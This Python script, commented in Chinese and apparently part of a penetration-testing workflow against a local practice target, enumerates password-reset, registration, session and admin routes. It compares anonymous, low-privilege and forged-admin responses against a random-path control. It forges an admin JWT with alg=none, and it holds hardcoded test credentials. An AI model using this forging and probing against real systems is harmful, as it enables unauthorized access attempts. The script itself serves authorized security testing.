#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""阴性验证矩阵：候选路径 x {GET, POST} x {匿名, 低权, 高权} + 随机路径控制组。

用途：证明「某类攻击面根本不存在」（密码重置 / 会话固定 / 注册 / 写面参数篡改 ...）。
判定：某候选的状态码与随机路径控制组不同 => 路由可能存在（401/403/400/200 都要转实体测试）；
      全部与控制组同形（通常 404）=> 阴性结论成立，按 report_finding(negative-verification, low) + fact 落库。

用法：
  1. 改 BASE / CONTROL / USER（高权身份默认用 alg=none 伪造；靶场验签就换成源码常量里的管理员口令）
  2. Write 落盘到任务目录，用绝对路径执行： python D:\\abs\\path\\absence_matrix.py
  3. 前后各看一次 /health 的 level，档位变了结果作废重跑

依赖：仅标准库。urllib 走 ProxyHandler({})，避免本机代理吃掉回环请求。
"""

import base64
import json
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:8890"          # TODO 改成目标
CONTROL = "/api/z9q-nonexistent-probe"  # 确定不存在的随机路径（控制组）
USER = ("alice", "alice123")            # 低权账号
ADMIN_CLAIM = {"sub": "root", "role": "admin", "tenant": "t0"}
TIMEOUT = 8
METHODS = ("GET", "POST")

STEMS = [
    "password/reset", "password/change", "password/forgot", "password/recover",
    "change-password", "forgot-password", "reset-password", "forgot", "recover",
    "register", "signup", "session", "sessions", "auth/token", "auth/refresh",
    "token/refresh", "verify", "otp", "account/recover", "account/password",
    "users/{id}", "user/{id}", "users/{id}/password", "user/{id}/password",
    "admin/users", "admin/user/{id}", "admin/session", "admin/token",
]

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def b64u(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def jwt_none(payload):
    head = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return head + "." + body + "."


def call(path, method="GET", token=None):
    headers = {"Accept": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, method=method, headers=headers)
    try:
        with OPENER.open(req, timeout=TIMEOUT) as resp:
            return resp.status, len(resp.read())
    except urllib.error.HTTPError as exc:
        return exc.code, len(exc.read())
    except Exception as exc:  # 连接失败 / 超时
        return "ERR:" + type(exc).__name__, 0


def get_json(path):
    try:
        req = urllib.request.Request(BASE + path, headers={"Accept": "application/json"})
        with OPENER.open(req, timeout=TIMEOUT) as resp:
            return json.loads(resp.read().decode())
    except Exception:
        return None


def login(user, password):
    req = urllib.request.Request(
        BASE + "/api/login",
        method="POST",
        data=json.dumps({"username": user, "password": password}).encode(),
        headers={"Content-Type": "application/json", "Accept": "application/json"},
    )
    try:
        with OPENER.open(req, timeout=TIMEOUT) as resp:
            return json.loads(resp.read().decode())["token"]
    except Exception:
        return None


def candidates():
    out = set()
    for prefix in ("/api/", "/"):
        for stem in STEMS:
            if "{id}" in stem:
                forms = [stem.replace("{id}", x) for x in ("1", "2", "me")]
            else:
                forms = [stem]
            out.update(prefix + form for form in forms)
    return sorted(out)


def main():
    level = (get_json("/health") or {}).get("level")
    tokens = {"anon": None, "user": login(*USER), "admin": jwt_none(ADMIN_CLAIM)}
    print("level:", level, "| user token:", "ok" if tokens["user"] else "FAIL")

    control = {m: call(CONTROL, m)[0] for m in METHODS}
    print("control:", control)

    hits = []
    total = 0
    for path in candidates():
        for method in METHODS:
            for who, token in tokens.items():
                status, length = call(path, method, token)
                total += 1
                if status != control[method]:
                    hits.append((path, method, who, status, length))

    print("-- requests:", total, "| candidates:", len(candidates()))
    if hits:
        print("-- NON-CONTROL responses (route may exist, go test them):")
        for row in hits:
            print("   ", row)
    else:
        print("-- all responses match control => 阴性结论成立（攻击面缺席）")

    print("level after:", (get_json("/health") or {}).get("level"))


if __name__ == "__main__":
    main()
